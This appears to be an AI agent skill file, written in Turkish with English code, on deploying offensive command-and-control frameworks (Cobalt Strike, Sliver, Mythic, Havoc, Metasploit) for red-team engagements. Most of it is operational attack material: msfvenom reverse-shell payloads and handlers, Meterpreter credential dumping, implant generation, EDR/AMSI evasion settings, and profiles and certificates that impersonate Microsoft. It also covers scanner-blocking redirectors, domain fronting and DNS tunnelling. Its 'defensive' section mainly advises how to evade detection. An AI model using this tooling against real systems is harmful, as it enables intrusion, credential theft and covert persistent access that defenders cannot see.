---
name: offensive-c2-frameworks
description: "Red team tatbikatları için Command and Control framework dağıtımı, yapılandırması ve operasyonel tradecraft. Cobalt Strike (malleable C2 profilleri, HTTP/HTTPS/DNS/SMB Beacon türleri, bellek içi yürütme için Beacon Object Files, sleep ve jitter ayarı, named pipe pivoting), Sliver (mTLS/WireGuard/DNS taşıma katmanlarıyla implant üretimi, operatör multiplayer modu, armory uzantıları), Mythic (Apollo/Poseidon/Medusa ile ajan ekosistemi, C2 profil yapılandırması, translation container'lar), Havoc (Ekko/Zilean ile sleep obfuscation içeren Demon ajanı, indirect syscalls, dotnet inline yürütme), Metasploit (msfvenom payload üretimi, multi/handler staging, Meterpreter post-exploitation modülleri), Apache mod_rewrite ve Nginx kullanan redirector mimarisi, CDN sağlayıcıları üzerinden domain fronting, kısıtlı ağ çıkışı (egress) için DNS tabanlı C2 ve altyapı OPSEC'i için TLS sertifika yönetimini kapsar. Araçlar: Cobalt Strike, Sliver, Mythic, Havoc, Metasploit Framework. …"
---

# Saldırı Odaklı C2 Framework'leri

Command and Control, sürdürülebilir her red team tatbikatının omurgasıdır. C2 framework'ünüz implant iletişimini, görev dağıtımını, post-exploitation'ı ve yanal hareket koordinasyonunu yönetir. Doğru framework'ü seçip yapılandırmak -- ve etrafına uygun altyapıyı katlamak -- operasyonunuzun ilk 48 saati atlatıp atlatmayacağını veya ilk erişimden dakikalar içinde yanıp söndüğünü belirler.

Bu skill, profesyonel red teaming'de karşılaştığınız ana C2 framework'lerini, operasyonel güvenlik için yapılandırmalarını, backend sunucularınızı koruyan altyapı desenlerini (pattern) ve tespit edilebilir operasyonları dayanıklı olanlardan ayıran tradecraft kararlarını kapsar. Bu araçları yalnızca nasıl dağıtacağınızı değil, belirli yapılandırma seçimlerinin modern EDR ve ağ izlemesine karşı neden önemli olduğunu da anlamanız beklenir.

## Hızlı Akış

1. Tatbikatınızın ağ kısıtlarını tanımlayın -- izin verilen çıkış protokollerini, proxy gereksinimlerini ve izleme durumunu belirleyin.
2. Hedef ortamın kısıtlarına göre birincil C2 framework'ünü ve taşıma katmanını seçin.
3. İmplantlarınızla team server'ınız arasında redirector altyapısı kurun -- team server'ı asla doğrudan açığa çıkarmayın.
4. İletişim profillerini hedef organizasyonun meşru trafik desenlerini taklit edecek biçimde yapılandırın.
5. İmplantları uygun sleep aralıkları, jitter ve kill date'lerle üretin.
6. Farklı taşıma katmanları ve altyapıyla birincil ve yedek C2 kanalları kurun.
7. Üretim hedeflerine dağıtmadan önce C2 trafiğunuzu tespit imzalarına karşı izleyin.

---

## Cobalt Strike

Cobalt Strike, hâlâ en yaygın dağıtılmış ticari C2 framework'tür. Gücü malleable C2 profillerinden, Beacon esnekliğinden ve olgun bir post-exploitation araç setinden gelir. Gizlilik için profil özelleştirmesi, sleep yönetimi ve BOF yürütmesiyle yapılandırırsınız.

### Malleable C2 Profilleri

Malleable profiller, Beacon'ın nasıl iletişim kuracağını tanımlar -- HTTP başlıkları, URI yolları, veri kodlaması ve TLS parametreleri. İyi hazırlanmış bir profil, belirli bir meşru uygulamayı taklit eder.

```text
# Example malleable profile -- mimicking Microsoft 365 traffic
set sleeptime "60000";
set jitter    "37";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0";
set data_jitter "50";

https-certificate {
    set C   "US";
    set ST  "Washington";
    set L   "Redmond";
    set O   "Microsoft Corporation";
    set OU  "Microsoft IT";
    set CN  "outlook.office365.com";
    set validity "365";
}

http-get {
    set uri "/owa/auth/logon.aspx /autodiscover/autodiscover.xml";

    client {
        header "Accept" "text/html,application/xhtml+xml";
        header "Accept-Language" "en-US,en;q=0.9";
        header "Connection" "keep-alive";

        metadata {
            base64url;
            prepend "session=";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "text/html; charset=utf-8";
        header "Server" "Microsoft-IIS/10.0";
        header "X-Powered-By" "ASP.NET";

        output {
            base64;
            prepend "<!DOCTYPE html><html><head></head><body>";
            append "</body></html>";
            print;
        }
    }
}

http-post {
    set uri "/owa/service.svc";
    set verb "POST";

    client {
        header "Content-Type" "application/json; charset=utf-8";

        id {
            base64url;
            prepend "token=";
            header "Cookie";
        }

        output {
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json";

        output {
            base64;
            print;
        }
    }
}
```

### Beacon Türleri ve Pivoting

```text
# Beacon types and their use cases:
# HTTP/HTTPS Beacon  -- standard egress, most flexible
# DNS Beacon         -- low-bandwidth, high-stealth for restrictive networks
# SMB Beacon         -- named pipe, for internal pivoting (no egress needed)
# TCP Beacon         -- bind/reverse TCP for internal pivoting

# Generate payloads via Cobalt Strike GUI or aggressor scripts
# Stageless is preferred for OPSEC -- avoids the staging handshake

# Named pipe pivoting: link internal hosts through SMB Beacons
# On pivot host with HTTPS Beacon:
#   beacon> link 10.10.10.50 \\.\pipe\msagent_89
# The SMB Beacon on 10.10.10.50 communicates through the pivot host

# Sleep and jitter configuration in Beacon
#   beacon> sleep 300 45
#   Sets 300-second sleep with 45% jitter (sleep varies 165-435 seconds)
#   High sleep + high jitter = harder to detect via beaconing analysis
```

### Beacon Object Files (BOF'lar)

BOF'lar, derlenmiş C kodunu yeni bir süreç (process) başlatmadan doğrudan Beacon'ın belleğinde yürütür -- süreç tabanlı tespitlerden kaçınmak için kritik önemdedir.

```c
/* example_bof.c -- inline whoami without spawning a child process */
#include <windows.h>
#include "beacon.h"

void go(char *args, int alen) {
    DWORD bufSize = 256;
    char username[256];
    char domain[256];

    WINBASEAPI BOOL WINAPI KERNEL32$GetUserNameA(LPSTR, LPDWORD);
    WINBASEAPI BOOL WINAPI ADVAPI32$GetUserNameA(LPSTR, LPDWORD);

    if (ADVAPI32$GetUserNameA(username, &bufSize)) {
        BeaconPrintf(CALLBACK_OUTPUT, "Username: %s", username);
    }
}
```

```text
# Compile and load BOF
# x86_64-w64-mingw32-gcc -c example_bof.c -o example_bof.o
# beacon> inline-execute example_bof.o

# Key BOF repositories for red teams:
#   - trustedsec/CS-Situational-Awareness-BOF (user/network enumeration)
#   - anthemtotheego/InlineWhispers (syscall-based BOFs)
#   - rvrsh3ll/BOF_Collection (mixed utility BOFs)
```

---

## Sliver

Sliver, mTLS, WireGuard, HTTP(S) ve DNS taşıma katmanlarına yerel destek sunan açık kaynaklı bir C2 framework'tür. Birden çok operatörün bir team server'ı paylaşmasını sağlayan multiplayer operasyonu destekler.

### İmplant Üretimi

```bash
# Start Sliver server
./sliver-server

# Generate implants with different transports

# mTLS implant -- encrypted, mutual authentication
sliver > generate --mtls 10.10.14.5 --os windows --arch amd64 \
    --name FINANCE-WS --skip-symbols --disable-sgn

# WireGuard implant -- encapsulated in WireGuard tunnel
sliver > generate --wg 10.10.14.5:53 --os windows --arch amd64 \
    --name FINANCE-WG --skip-symbols

# DNS implant -- for highly restrictive networks
sliver > generate --dns c2.example.com --os windows --arch amd64 \
    --name FINANCE-DNS --skip-symbols

# HTTP(S) implant with custom parameters
sliver > generate --http https://cdn.example.com --os windows --arch amd64 \
    --name FINANCE-HTTPS --skip-symbols \
    --seconds 60 --jitter 30

# Start matching listeners
sliver > mtls --lhost 0.0.0.0 --lport 8888
sliver > wg --lport 53
sliver > dns --domains c2.example.com
sliver > https --domain cdn.example.com --lport 443
```

### Operatör Multiplayer ve Armory

```bash
# Multiplayer: generate operator configs for team members
sliver > new-operator --name operator1 --lhost teamserver.internal
# Distribute the resulting .cfg file to operators

# Armory: install community extensions
sliver > armory install rubeus
sliver > armory install seatbelt
sliver > armory install sharp-hound-4

# Use extensions in a session
sliver (FINANCE-WS) > rubeus kerberoast
sliver (FINANCE-WS) > seatbelt -- -group=all

# Pivoting through Sliver
sliver (FINANCE-WS) > portfwd add --bind 127.0.0.1:9050 --remote 172.16.0.10:445
sliver (FINANCE-WS) > socks5 start
```

---

## Mythic

Mythic, web tabanlı bir arayüze ve ajanlar, C2 profilleri ve translation container'lar için eklenti mimarisine sahip modüler bir C2 platformudur. Ajanları hedef OS ve yetenek gereksinimlerine göre seçersiniz.

### Ajan Seçimi ve Dağıtımı

```bash
# Install Mythic
git clone https://github.com/its-a-feature/Mythic.git
cd Mythic
./mythic-cli install github https://github.com/MythicAgents/apollo
./mythic-cli install github https://github.com/MythicAgents/poseidon
./mythic-cli install github https://github.com/MythicAgents/medusa
./mythic-cli install github https://github.com/MythicC2Profiles/http

# Start Mythic
./mythic-cli start

# Agent capabilities:
# Apollo    -- Windows C# agent, inline .NET assembly, token manipulation
# Poseidon  -- macOS/Linux Go agent, SSH spawning, keylogging
# Medusa    -- Python agent, cross-platform, extensible
```

### C2 Profil Yapılandırması

```json
{
    "name": "http_profile",
    "is_p2p": false,
    "parameters": [
        {
            "name": "callback_host",
            "value": "https://cdn-static.example.com"
        },
        {
            "name": "callback_port",
            "value": 443
        },
        {
            "name": "callback_interval",
            "value": 60
        },
        {
            "name": "callback_jitter",
            "value": 37
        },
        {
            "name": "headers",
            "value": {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
                "Accept": "text/html,application/xhtml+xml",
                "Host": "cdn-static.example.com"
            }
        },
        {
            "name": "get_uri",
            "value": "/api/v1/content"
        },
        {
            "name": "post_uri",
            "value": "/api/v1/telemetry"
        }
    ]
}
```

---

## Havoc

Havoc, sleep obfuscation, indirect syscalls ve donanım kesme noktası (hardware breakpoint) tabanlı AMSI/ETW bypass'ları dahil gelişmiş kaçınma (evasion) yetenekleri sunan Demon ajanıyla öne çıkan modern bir C2 framework'tür.

### Demon Ajan Yapılandırması

```yaml
# Havoc teamserver configuration -- havoc.yaotl
Teamserver:
  Host: "0.0.0.0"
  Port: 40056
  Build:
    Compiler64: "/usr/bin/x86_64-w64-mingw32-gcc"
    Nasm: "/usr/bin/nasm"

Operators:
  - Name: "operator1"
    Password: "Sup3rS3cure!"

Listeners:
  - Name: "HTTPS-Primary"
    Protocol: "Https"
    Host: "10.10.14.5"
    Port: 443
    Secure: true
    Uris:
      - "/api/v2/session"
      - "/api/v2/health"
      - "/api/v2/telemetry"
    Headers:
      - "Content-Type: application/json"
      - "Server: nginx/1.24.0"
      - "X-Request-Id: "
```

### Sleep Obfuscation ve Evasion

```text
# Demon sleep obfuscation techniques:
# Ekko   -- timer-queue based, encrypts Beacon in memory during sleep
# Zilean -- similar approach using undocumented APIs
# Foliage -- APC-based sleep obfuscation

# Demon agent generation options:
# - Indirect syscalls: bypass user-mode hooks by resolving syscall numbers dynamically
# - Sleep mask: encrypt agent memory during sleep to evade memory scanners
# - Stack spoofing: manipulate return addresses to hide call origin
# - AMSI/ETW patching: hardware breakpoints avoid in-memory patching detection

# In the Havoc UI:
# Payload > Generate > Demon
#   Sleep Technique: Ekko
#   Indirect Syscalls: Enabled
#   Sleep Mask: Enabled
#   AMSI/ETW Bypass: Hardware Breakpoints
#   Sleep: 60
#   Jitter: 40
```

---

## Metasploit Framework

Metasploit, payload üretimi, ilk erişim istismarı (exploit) ve ticari araçların olmadığı ortamlar için hâlâ vazgeçilmezdir. Payload üretimi için msfvenom'u, callback'leri yakalamak için multi/handler'ı kullanırsınız.

### msfvenom ile Payload Üretimi

```bash
# Staged vs Stageless:
# Staged (windows/meterpreter/reverse_https) -- small initial payload, downloads stage
# Stageless (windows/meterpreter_reverse_https) -- full payload, no staging handshake

# Windows stageless HTTPS Meterpreter
msfvenom -p windows/x64/meterpreter_reverse_https \
    LHOST=10.10.14.5 LPORT=443 \
    HttpUserAgent="Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
    StagerVerifySSLCert=true \
    HandlerSSLCert=/opt/certs/c2.pem \
    -f exe -o payload.exe

# C# shellcode for custom loaders
msfvenom -p windows/x64/meterpreter_reverse_https \
    LHOST=10.10.14.5 LPORT=443 \
    -f csharp -o shellcode.cs

# Linux ELF payload
msfvenom -p linux/x64/meterpreter_reverse_tcp \
    LHOST=10.10.14.5 LPORT=4444 \
    -f elf -o payload.elf

# macOS Mach-O payload
msfvenom -p osx/x64/meterpreter_reverse_tcp \
    LHOST=10.10.14.5 LPORT=4444 \
    -f macho -o payload.macho
```

### Multi/Handler Yapılandırması

```ruby
# Resource script: handler.rc
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_https
set LHOST 0.0.0.0
set LPORT 443
set HttpUserAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
set HandlerSSLCert /opt/certs/c2.pem
set StagerVerifySSLCert true
set SessionCommunicationTimeout 600
set ExitOnSession false
set EnableStageEncoding true
set AutoRunScript "post/windows/manage/migrate"
run -j

# Launch with resource script
# msfconsole -r handler.rc
```

```bash
# Post-exploitation essentials in Meterpreter
# meterpreter> getuid
# meterpreter> sysinfo
# meterpreter> migrate -N explorer.exe
# meterpreter> load kiwi
# meterpreter> creds_all
# meterpreter> portfwd add -l 9050 -p 445 -r 172.16.0.10
# meterpreter> run post/multi/manage/autoroute
# meterpreter> background
# msf6> use auxiliary/server/socks_proxy
# msf6> run
```

---

## Redirector Altyapısı

Team server'ınızı asla doğrudan hedef ağlara açığa çıkarmayın. Redirector'lar implantlarınızla C2 sunucunuz arasına oturur; taramaları emer ve atılabilir (disposable) frontend altyapısı sağlar.

### Apache mod_rewrite Redirector'ları

```apache
# /etc/apache2/sites-enabled/redirector.conf
# Redirect valid C2 traffic to team server, send everything else to a decoy

<VirtualHost *:443>
    ServerName cdn-static.example.com
    SSLEngine on
    SSLCertificateFile /etc/letsencrypt/live/cdn-static.example.com/fullchain.pem
    SSLCertificateKeyFile /etc/letsencrypt/live/cdn-static.example.com/privkey.pem

    RewriteEngine On

    # Block common scanners and researchers
    RewriteCond %{HTTP_USER_AGENT} (curl|wget|python|scanner|nikto|nmap) [NC]
    RewriteRule ^.*$ https://www.microsoft.com/ [L,R=302]

    # Require correct URI paths matching your C2 profile
    RewriteCond %{REQUEST_URI} ^/owa/auth/logon\.aspx$ [OR]
    RewriteCond %{REQUEST_URI} ^/owa/service\.svc$ [OR]
    RewriteCond %{REQUEST_URI} ^/autodiscover/autodiscover\.xml$
    RewriteRule ^.*$ https://teamserver.internal:443%{REQUEST_URI} [P,L]

    # Everything else goes to a legitimate-looking decoy
    RewriteRule ^.*$ https://www.microsoft.com/ [L,R=302]

    ProxyPassReverse / https://teamserver.internal:443/
</VirtualHost>
```

### CDN Fronting ve Domain Borrowing

```text
# Domain fronting: use a CDN where the Host header routes to your backend
# The outer TLS SNI shows a legitimate domain; the inner Host header reaches your C2

# Example with a CDN:
# 1. Register your backend with the CDN (e.g., cdn-12345.example-cdn.net)
# 2. In your C2 profile, set Host header to your CDN endpoint
# 3. Implants connect to a high-reputation CDN IP
# 4. Network monitors see traffic to the CDN, not your server

# Malleable profile snippet for CDN fronting
http-get {
    set uri "/content/static/js/app.js";
    client {
        header "Host" "your-tenant.cdn-provider.net";
        header "Accept" "*/*";
    }
}

# Domain borrowing: use an abandoned or unmonitored subdomain
# on a trusted domain that points to infrastructure you control
# Requires finding dangling CNAME or A records
```

---

## DNS Tabanlı C2

DNS C2, 53. port üzerinden çalışır ve sıklıkla güvenlik duvarı kısıtlamalarını aşar. Denge şudur: bant genişliği -- DNS kanalları yavaş ama dayanıklıdır.

```bash
# DNS C2 infrastructure setup
# 1. Register a domain: c2ops.example.com
# 2. Create NS records pointing a subdomain to your team server
#    dns.c2ops.example.com  NS  ns1.c2ops.example.com
#    ns1.c2ops.example.com  A   <team-server-ip>

# 3. Configure Cobalt Strike DNS listener
#    Listeners > Add > Beacon DNS
#    DNS Hosts: dns.c2ops.example.com
#    DNS Port (Bind): 53

# 4. Sliver DNS listener
# sliver > dns --domains dns.c2ops.example.com --lport 53

# Verify DNS resolution reaches your server
dig A test.dns.c2ops.example.com @8.8.8.8
# If your team server receives the query, DNS C2 will function

# DNS over HTTPS (DoH) for the implant's DNS resolution
# prevents local DNS logging while maintaining DNS-based C2 transport
```

---

## Sertifika Yönetimi

C2 altyapınız üzerindeki TLS sertifikaları hem OPSEC'i hem de implant güven doğrulamasını etkiler.

```bash
# Let's Encrypt for legitimate-looking certificates
certbot certonly --standalone -d cdn-static.example.com \
    --agree-tos --email ops@example.com

# Self-signed with matching metadata for internal redirectors
openssl req -x509 -newkey rsa:4096 -sha256 -days 365 \
    -keyout c2.key -out c2.crt -nodes \
    -subj "/C=US/ST=Washington/L=Redmond/O=Microsoft Corporation/CN=outlook.office365.com" \
    -addext "subjectAltName=DNS:outlook.office365.com,DNS:*.office365.com"

# PKCS12 bundle for Cobalt Strike
openssl pkcs12 -export -in c2.crt -inkey c2.key -out c2.p12 \
    -name "outlook.office365.com" -passout pass:changeit

# Import into Cobalt Strike keystore
keytool -importkeystore -srckeystore c2.p12 -srcstoretype PKCS12 \
    -destkeystore c2.store -deststoretype JKS \
    -srcstorepass changeit -deststorepass changeit

# Certificate pinning in implants prevents MitM from security appliances
# Cobalt Strike: set trust_x509_c2 in malleable profile
# Sliver: mTLS provides mutual authentication by default
```

---

## Tespit / Savunmacı Bakış Açısı

Ağ savunmacıları ve threat hunter'lar C2'yi birden çok katmanda hedefler:

- **JA3/JA3S parmak izi**: TLS client ve server hello parmak izleri, C2 framework'lerini tanımlayabilir. Cobalt Strike'ın varsayılan Java TLS yığını (stack) ayırt edici JA3 hash'leri üretir. Çözüm: özel bir TLS yığını kullanın veya CDN'in JA3S'ini devralmak için CDN fronting kullanın.
- **Beacon analizi**: Düzenli callback aralıkları, jitter olsa bile istatistiksel desenler üretir. Ağ tespit araçları (Rita, Zeek) bağlantı meta verileri üzerinde frekans analizi yapar. Çözüm: yüksek jitter (%40+), değişken sleep, yalnızca etkileşimsel callback'ler.
- **HTTP profil imzaları**: Varsayılan malleable profillerin yayınlanmış imzaları vardır. Savunmacılar, threat intel'de paylaşılan profil yapılandırmalarından göstergeler (indicator) çıkarır. Çözüm: özel profiller hazırlayın, herkese açık şablonlardan kaçının, c2lint ile bilinen imza setlerine karşı doğrulayın.
- **DNS tünelleme tespiti**: Tek bir alan adına (domain) yüksek sorgu hacmi ve yüksek entropili subdomain etiketleri, DNS C2'yi işaret eder. Çözüm: DNS callback'lerine hız sınırı koyun, kısa etiketler kullanın, meşru sorgularla harmanlayın.
- **Bellek taraması**: EDR ajanları, süreç belleğini bilinen C2 framework string'leri, yansıtıcı (reflective) loader stub'ları ve shellcode desenleri için tarar. Çözüm: sleep obfuscation, bellek içi şifreleme, fork-and-run yerine BOF'lar.
- **Sertifika anomalileri**: Self-signed sertifikalar, meta verisi alan adıyla uyuşmayan sertifikalar veya kısa ömürlü sertifikalar alarm üretir. Çözüm: Let's Encrypt üzerinden CA-issued meşru sertifikalar kullanın.
- **Named pipe izleme**: Sysmon EventID 17/18, named pipe oluşturma ve bağlantıyı loglar; SMB Beacon pivoting'inizi ortaya çıkarır. Çözüm: meşru Windows servislerini taklit eden pipe adları kullanın.

---

## Tatbikat Cheat Sheet'i

| Framework       | Taşıma Katmanı     | Gizlilik Özelliği         | En İyi Kullanım Senaryosu       | MITRE ID  |
|-----------------|--------------------|---------------------------|---------------------------------|-----------|
| Cobalt Strike   | HTTPS/DNS/SMB      | Malleable profiler, BOF   | Tam kapsamlı red team           | T1071.001 |
| Sliver          | mTLS/WireGuard/DNS | Multiplayer, armory       | CS'ye açık kaynak alternatif    | T1573.002 |
| Mythic          | HTTP(S)            | Modüler ajanlar/profiller | Özel ajan gereksinimleri        | T1071.001 |
| Havoc           | HTTPS              | Ekko sleep, indirect syscalls | EDR yoğun ortamlar          | T1573.001 |
| Metasploit      | HTTPS/TCP          | Geniş modül kütüphanesi   | İlk erişim, CTF, laboratuvar    | T1071.001 |

| Altyapı           | Amaç                             | Ana Yapılandırma                    |
|-------------------|----------------------------------|--------------------------------------|
| Apache redirector | Taramalardan C2'yi filtrelemek   | Profile uyan mod_rewrite kuralları   |
| CDN fronting      | C2'yi güvenilir domainlerin ardına gizlemek | Backend'e Host header yönlendirme |
| DNS C2            | Güvenlik duvarı kısıtlarını aşmak| Team server'a NS delegation          |
| TLS sertifikaları | Sertifika tabanlı alarmları önlemek | Let's Encrypt veya metadata eşleşmeli |

---

## Temel Kaynaklar

- MITRE ATT&CK T1071 - Application Layer Protocol: https://attack.mitre.org/techniques/T1071/
- MITRE ATT&CK T1573 - Encrypted Channel: https://attack.mitre.org/techniques/T1573/
- MITRE ATT&CK T1090 - Proxy: https://attack.mitre.org/techniques/T1090/
- Cobalt Strike Documentation: https://hstechdocs.helpsystems.com/manuals/cobaltstrike/
- Sliver C2 Wiki: https://github.com/BishopFox/sliver/wiki
- Mythic Documentation: https://docs.mythic-c2.net/
- Havoc Framework: https://github.com/HavocFramework/Havoc
- Metasploit Framework: https://docs.metasploit.com/
- Red Team Infrastructure Wiki: https://github.com/bluscreenofjeff/Red-Team-Infrastructure-Wiki
- Malleable C2 Profile Collection: https://github.com/threatexpress/malleable-c2
- RITA (Real Intelligence Threat Analytics): https://github.com/activecm/rita
